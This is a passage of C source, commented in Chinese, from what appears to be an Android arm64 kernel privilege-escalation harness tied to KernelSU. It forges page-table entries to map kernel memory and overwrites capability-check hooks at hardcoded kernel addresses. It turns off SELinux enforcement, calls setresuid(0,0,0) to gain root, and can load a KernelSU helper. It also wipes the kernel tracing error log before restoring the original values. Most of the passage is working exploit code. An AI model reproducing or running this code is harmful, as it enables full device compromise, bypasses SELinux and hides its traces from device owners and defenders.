        char *ib = NULL; size_t in = 0;
        int ir = kg_read_file("/proc/iomem", &ib, &in);
        int kcode = 0;
        if (ir == 0 && ib) {
            const char *p = kg_memmem(ib, in, "Kernel code");
            if (p) {
                /* find start of line */
                const char *ls = p;
                while (ls > ib && ls[-1] != '\n') ls--;
                size_t l = 0;
                while (p + l < ib + in && p[l] != '\n' && l < 100) l++;
                logmsg("KSUGATE iomem Kernel code: %.*s", (int)(p + l - ls), ls);
                unsigned long long a = strtoull(ls, NULL, 16);
                kcode = (a != 0);
            }
        }
        logmsg("KSUGATE iomem read rc=%d len=%zu kcode_nonzero=%d", ir, in, kcode);
        kg_check(ir == 0 && kcode, "iomem_real_addrs");
        free(ib);
    }
    {
        void *p = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        int ok = 0;
        if (p != MAP_FAILED) {
            *(volatile char *)p = 0x5a;
            int fd = open("/proc/self/pagemap", O_RDONLY);
            if (fd >= 0) {
                uint64_t ent = 0;
                off_t off = (off_t)(((uintptr_t)p >> 12) * 8);
                ssize_t n = pread(fd, &ent, 8, off);
                close(fd);
                uint64_t pfn = ent & ((1ULL << 55) - 1);
                int present = (ent >> 63) & 1;
                logmsg("KSUGATE pagemap va=%p present=%d pfn=0x%llx struct_page=0x%llx",
                       p, present, (unsigned long long)pfn,
                       (unsigned long long)(0xfffffffec0000000ULL + pfn * 64));
                ok = (n == 8 && present && pfn != 0);
            } else {
                logmsg("KSUGATE pagemap open errno=%d", errno);
            }
            munmap(p, 4096);
        }
        kg_check(ok, "pagemap_pfn");
    }
    {
        struct { uint32_t map_type, key_size, value_size, max_entries, map_flags; uint32_t pad[8]; } attr;
        memset(&attr, 0, sizeof(attr));
        attr.map_type = 2; /* BPF_MAP_TYPE_ARRAY */
        attr.key_size = 4;
        attr.value_size = 8;
        attr.max_entries = 1;
        errno = 0;
        long fd = syscall(__NR_bpf, 0 /* BPF_MAP_CREATE */, &attr, sizeof(attr));
        int e = errno;
        logmsg("KSUGATE bpf(BPF_MAP_CREATE ARRAY) fd=%ld errno=%d (%s)", fd, e, strerror(e));
        kg_check(fd >= 0, "bpf_map_create");
        if (fd >= 0) close((int)fd);
    }

    logmsg("KSUGATE[%s] done fail=%d", tag ? tag : "?", kg_fail);
    return kg_fail;
}

/* ---- 自映射路线（L2/L3）共用：用自映射把 PA_K/PA_S 映射到未使用 PTE 槽，
 * 校验槽位后开 G1 门，执行 ksu_gate_tests，再恢复 keys/enforcing。
 * pte 为 PTE 页自映射视图；k_idx/s_idx 必须是此前未访问过的 PTE 下标
 * （避免陈旧 TLB）。返回失败计数（0=全部通过）。 */
#ifdef KSU_UMH_INC
static uint64_t kg_umh_obj = 0;   /* uhid_device object (direct map), set by caller */
#endif
#ifndef KG_OFF_PA_K
#define KG_OFF_PA_K 0x2991000ULL
#endif
#ifndef KG_OFF_PA_S
#define KG_OFF_PA_S 0x299a000ULL
#endif
#ifndef KG_SLOT_CAPSET_0
#define KG_SLOT_CAPSET_0 0x888
#define KG_SLOT_CAPSET_1 0x8a0
#define KG_SLOT_CAPSET_2 0x8b8
#define KG_SLOT_CAPABLE_0 0x900
#define KG_SLOT_CAPABLE_1 0x918
#define KG_SLOT_CAPABLE_2 0x930
#define KG_SLOT_CAPABLE_3 0x948
#define KG_OFF_ENFORCING 0x630
#endif
#define KG_LK_CAP_CAPABLE       0xffffffc080227b6cULL
#define KG_LK_SAFESETID_CAPABLE 0xffffffc08024e554ULL
#define KG_LK_SELINUX_CAPABLE   0xffffffc0800b4964ULL
#define KG_LK_BPF_LSM_CAPABLE   0xffffffc08024d94cULL
#define KG_LK_CAP_CAPSET        0xffffffc08031c5e4ULL
#define KG_LK_SELINUX_CAPSET    0xffffffc080934150ULL
#define KG_LK_BPF_LSM_CAPSET    0xffffffc0806993b0ULL

static int ksu_gate_selfmap_run(volatile uint64_t *pte, uint8_t *region,
                                int k_idx, int s_idx, uint64_t pa_base,
                                uint64_t slide, uint64_t pte_flags, const char *tag) {
    int fails = 0;
    /* 严禁对伪造 PTE 做 mprotect：arm64 私有可写映射的 protection_map 是
     * PAGE_READONLY，mprotect(PROT_READ|WRITE) 后 PTE 仍是只读；随后首次写入
     * 会触发 do_wp_page->wp_page_copy，对内核页 put_page（Bad page state）、
     * 给 VMA 创建 anon_vma（fork 随之复制伪造 PTE），并让后续写落到 COW 副本。
     * 伪造 PTE 必须保持可写（PTE_DBM 置位、RDONLY 清零，AttrIndx=0 Normal WB），
     * 使写入不触发缺页、VMA 保持 anon_vma==NULL（fork 跳过该 VMA）。 */
    uint64_t exp_c0 = KG_LK_CAP_CAPABLE + slide, exp_c1 = KG_LK_SAFESETID_CAPABLE + slide;
    uint64_t exp_c2 = KG_LK_SELINUX_CAPABLE + slide, exp_c3 = KG_LK_BPF_LSM_CAPABLE + slide;
    uint64_t exp_s0 = KG_LK_CAP_CAPSET + slide, exp_s1 = KG_LK_SELINUX_CAPSET + slide;
    uint64_t exp_s2 = KG_LK_BPF_LSM_CAPSET + slide;
    /* A5 载荷把整页 512 个 PTE 都写成“有效”描述符（PTE[16i]=0xffffffff →
     * PA 0xfffff000 AttrIndx=7；其余 PTE_zero → 零页）。若目标 VA 在写新 PTE
     * 之前被 CPU 预取/推测 walk 过（例如自映射页 PTE[17] 的相邻页 16/18，或
     * 门控 store 可见前越过 logmsg 的推测读取），TLB 会按旧 PTE 填出陈旧翻译：
     * 实测 PTE[16] 间歇读到 PA 0xfffff000 的固定垃圾值（c0=0 c1=0x100000c00000
     * c2=0x10000000000 s0=1），PTE[18] 读到零页；而远离已访问页（0/1/17/44/300）
     * 的 PTE[256] 一直正常。对策：
     * 1) 候选 PTE 对全部远离已访问页：(100,200)、(120,220)、(140,240)、
     *    (160,230)、(180,250)；
     * 2) 每对先把两个 PTE 置 0 并 DSB+ISB（使门控内的推测 walk 只看到无效
     *    PTE，不填 TLB），logmsg（系统调用屏障）后再写 PA_K/PA_S 并 DSB+ISB；
     * 3) 读 7 槽 + active + enforcing，全部匹配即采用；否则换下一对重试。 */
    int cand[5][2] = { {k_idx, s_idx}, {120, 220}, {140, 240}, {160, 230}, {180, 250} };
    int slots_ok = 0;
    volatile uint8_t *k = NULL, *s = NULL;
    uint64_t o_c0 = 0, o_c1 = 0, o_c2 = 0, o_c3 = 0, o_s0 = 0, o_s1 = 0, o_s2 = 0;
    uint8_t enf = 0;
    for (int ci = 0; ci < 5 && !slots_ok; ci++) {
        int ki = cand[ci][0], si = cand[ci][1];
        pte[ki] = 0;
        pte[si] = 0;
        kg_dsb_ish();
        kg_isb();
        logmsg("KSUGATE[%s] selfmap escalate: PTE[%d]=PA_K(0x%llx) PTE[%d]=PA_S(0x%llx)",
               tag ? tag : "?", ki, (unsigned long long)(pa_base + KG_OFF_PA_K),
               si, (unsigned long long)(pa_base + KG_OFF_PA_S));
        pte[ki] = (pa_base + KG_OFF_PA_K) | pte_flags;
        pte[si] = (pa_base + KG_OFF_PA_S) | pte_flags;
        kg_dsb_ish();
        kg_isb();
        logmsg("KSUGATE[%s] pte readback k[%d]=0x%llx s[%d]=0x%llx",
               tag ? tag : "?", ki, (unsigned long long)pte[ki],
               si, (unsigned long long)pte[si]);
        volatile uint8_t *kc = region + (size_t)ki * 0x1000;
        volatile uint8_t *sc = region + (size_t)si * 0x1000;
        uint64_t c0 = *(volatile uint64_t *)(kc + KG_SLOT_CAPABLE_0);
        uint64_t c1 = *(volatile uint64_t *)(kc + KG_SLOT_CAPABLE_1);
        uint64_t c2 = *(volatile uint64_t *)(kc + KG_SLOT_CAPABLE_2);
        uint64_t c3 = *(volatile uint64_t *)(kc + KG_SLOT_CAPABLE_3);
        uint64_t s0 = *(volatile uint64_t *)(kc + KG_SLOT_CAPSET_0);
        uint64_t s1 = *(volatile uint64_t *)(kc + KG_SLOT_CAPSET_1);
        uint64_t s2 = *(volatile uint64_t *)(kc + KG_SLOT_CAPSET_2);
        uint32_t a0 = *(volatile uint32_t *)(kc + KG_SLOT_CAPABLE_0 + 8);
        uint32_t a1 = *(volatile uint32_t *)(kc + KG_SLOT_CAPABLE_1 + 8);
        uint32_t a2 = *(volatile uint32_t *)(kc + KG_SLOT_CAPABLE_2 + 8);
        uint32_t a3 = *(volatile uint32_t *)(kc + KG_SLOT_CAPABLE_3 + 8);
        uint32_t as0 = *(volatile uint32_t *)(kc + KG_SLOT_CAPSET_0 + 8);
        uint32_t as1 = *(volatile uint32_t *)(kc + KG_SLOT_CAPSET_1 + 8);
        uint32_t as2 = *(volatile uint32_t *)(kc + KG_SLOT_CAPSET_2 + 8);
        uint8_t e = *(volatile uint8_t *)(sc + KG_OFF_ENFORCING);
        logmsg("KSUGATE[%s] slots[PTE %d/%d] c0=0x%llx c1=0x%llx c2=0x%llx c3=0x%llx s0=0x%llx s1=0x%llx s2=0x%llx enf=%u",
               tag ? tag : "?", ki, si, (unsigned long long)c0, (unsigned long long)c1,
               (unsigned long long)c2, (unsigned long long)c3, (unsigned long long)s0,
               (unsigned long long)s1, (unsigned long long)s2, e);
        int ok = (c0 == exp_c0 && c1 == exp_c1 && c2 == exp_c2 && c3 == exp_c3 &&
                  s0 == exp_s0 && s1 == exp_s1 && s2 == exp_s2 &&
                  a0 == 1 && a1 == 1 && a2 == 1 && a3 == 1 &&
                  as0 == 1 && as1 == 1 && as2 == 1 && e == 1);
        if (ok) {
            k = kc; s = sc; k_idx = ki; s_idx = si;
            o_c0 = c0; o_c1 = c1; o_c2 = c2; o_c3 = c3;
            o_s0 = s0; o_s1 = s1; o_s2 = s2;
            enf = e;
            slots_ok = 1;
            if (ci > 0)
                logmsg("KSUGATE[%s] fresh-index retry recovered slots (PTE[%d]/PTE[%d])",
                       tag ? tag : "?", ki, si);
        } else {
            logmsg("KSUGATE[%s] candidate PTE[%d]/PTE[%d] mismatch, trying next",
                   tag ? tag : "?", ki, si);
        }
    }
    (void)enf;
    kg_check(slots_ok, "selfmap_slots_match_expected");
    if (!slots_ok) {
        logmsg("KSUGATE[%s] slot verification failed -> skip escalate", tag ? tag : "?");
        return 1;
    }
    /* 开 G1 门 */
    *(volatile uint64_t *)(k + KG_SLOT_CAPABLE_0) = o_c3;
    *(volatile uint64_t *)(k + KG_SLOT_CAPABLE_1) = o_c3;
    *(volatile uint64_t *)(k + KG_SLOT_CAPABLE_2) = o_c3;
    *(volatile uint64_t *)(k + KG_SLOT_CAPSET_0) = o_s2;
    *(volatile uint64_t *)(k + KG_SLOT_CAPSET_1) = o_s2;
    *(volatile uint64_t *)(k + KG_SLOT_CAPSET_2) = o_s2;
    kg_dsb_ish();
    *(volatile uint8_t *)(s + KG_OFF_ENFORCING) = 0;
    kg_dsb_ish();
    {
        struct { uint32_t version; int pid; } hdr = { 0x20080522, 0 };
        struct { uint32_t effective, permitted, inheritable; } data[2];
        data[0].effective = data[0].permitted = data[0].inheritable = 0xffffffffu;
        data[1].effective = data[1].permitted = data[1].inheritable = 0x1ffu;
        long cr = syscall(SYS_capset, &hdr, data);
        logmsg("KSUGATE[%s] capset rc=%ld errno=%d", tag ? tag : "?", cr, errno);
        int sr = setresuid(0, 0, 0);
        logmsg("KSUGATE[%s] setresuid(0,0,0) rc=%d errno=%d uid=%d euid=%d",
               tag ? tag : "?", sr, errno, (int)getuid(), (int)geteuid());
        kg_check(getuid() == 0 && geteuid() == 0, "uid_is_0");
        if (getuid() != 0 || geteuid() != 0) fails++;
    }
#ifdef KSU_UMH_INC
    /* 可选 UMH 通道：kernelsu 未 Live 时用内核域 UMH helper（libksud late-load）
     * 代替 shell 域 ksud，无需依赖 capset/static_call 旁路即可加载。
     * 调用方在调用前设置 kg_umh_obj = uhid_device 对象地址并设置 KSU_GATE_UMH=1。 */
    if (getenv("KSU_GATE_UMH") && kg_umh_obj) {
        char ml[256] = {0};
        int st = kg_module_state("kernelsu", ml, sizeof(ml));
        int umh_force = (getenv("KSU_UMH_FORCE") != NULL);
        if (st != 1 || umh_force) {
            if (st == 1) logmsg("KSUGATE UMH channel: forced on live boot (KSU_UMH_FORCE) for code-path validation");
            const char *uh = getenv("KSU_UMH_HELPER");
            const char *um = getenv("KSU_UMH_MARKER");
            if (!uh || !*uh) uh = "/data/local/tmp/umh_ksu_helper";
            if (!um || !*um) um = "/data/local/tmp/ksu_load_marker.txt";
            int ur = ksu_umh_trigger(pte, region, kg_umh_obj, slide, pte_flags,
                                     uh, um, "KSU_HELPER_DONE", 25000, "GATE");
            int wi = kg_wait_module_live("kernelsu", 200);
            logmsg("KSUGATE UMH channel: trigger=%d live_poll=%d", ur, wi);
            kg_check(ur == 0 && wi >= 0, "umh_ksud_late_load_live");
            /* helper 退出前把 enforcing 恢复为 1：重新打开 permissive 窗口 */
            *(volatile uint8_t *)(s + KG_OFF_ENFORCING) = 0;
            kg_dsb_ish();
            long rb = -1;
            kg_read_int_file("/sys/fs/selinux/enforce", &rb);
            logmsg("KSUGATE UMH channel: re-assert enforcing=0 (readback=%ld)", rb);
        } else {
            logmsg("KSUGATE UMH channel: kernelsu already live [%s] (skip)", ml);
        }
    }
#endif
    fails += ksu_gate_tests(slide, tag, s + KG_OFF_ENFORCING);
    /* 恢复 keys */
    *(volatile uint64_t *)(k + KG_SLOT_CAPABLE_0) = o_c0;
    *(volatile uint64_t *)(k + KG_SLOT_CAPABLE_1) = o_c1;
    *(volatile uint64_t *)(k + KG_SLOT_CAPABLE_2) = o_c2;
    *(volatile uint64_t *)(k + KG_SLOT_CAPSET_0) = o_s0;
    *(volatile uint64_t *)(k + KG_SLOT_CAPSET_1) = o_s1;
    *(volatile uint64_t *)(k + KG_SLOT_CAPSET_2) = o_s2;
    kg_dsb_ish();
    int restored = (*(volatile uint64_t *)(k + KG_SLOT_CAPABLE_0) == o_c0 &&
                    *(volatile uint64_t *)(k + KG_SLOT_CAPABLE_1) == o_c1 &&
                    *(volatile uint64_t *)(k + KG_SLOT_CAPABLE_2) == o_c2 &&
                    *(volatile uint64_t *)(k + KG_SLOT_CAPSET_0) == o_s0 &&
                    *(volatile uint64_t *)(k + KG_SLOT_CAPSET_1) == o_s1 &&
                    *(volatile uint64_t *)(k + KG_SLOT_CAPSET_2) == o_s2);
    kg_check(restored, "static_call_keys_restored");
    if (!restored) fails++;
    {
        int efd = open("/sys/kernel/tracing/error_log", O_WRONLY | O_TRUNC);
        if (efd >= 0) close(efd);
        logmsg("KSUGATE[%s] error_log truncate fd=%d errno=%d", tag ? tag : "?", efd, errno);
    }
    *(volatile uint8_t *)(s + KG_OFF_ENFORCING) = 1;
    kg_dsb_ish();
    int enf1 = (*(volatile uint8_t *)(s + KG_OFF_ENFORCING) == 1);
    kg_check(enf1, "enforcing_restored_1");
    if (!enf1) fails++;
    return fails;
}
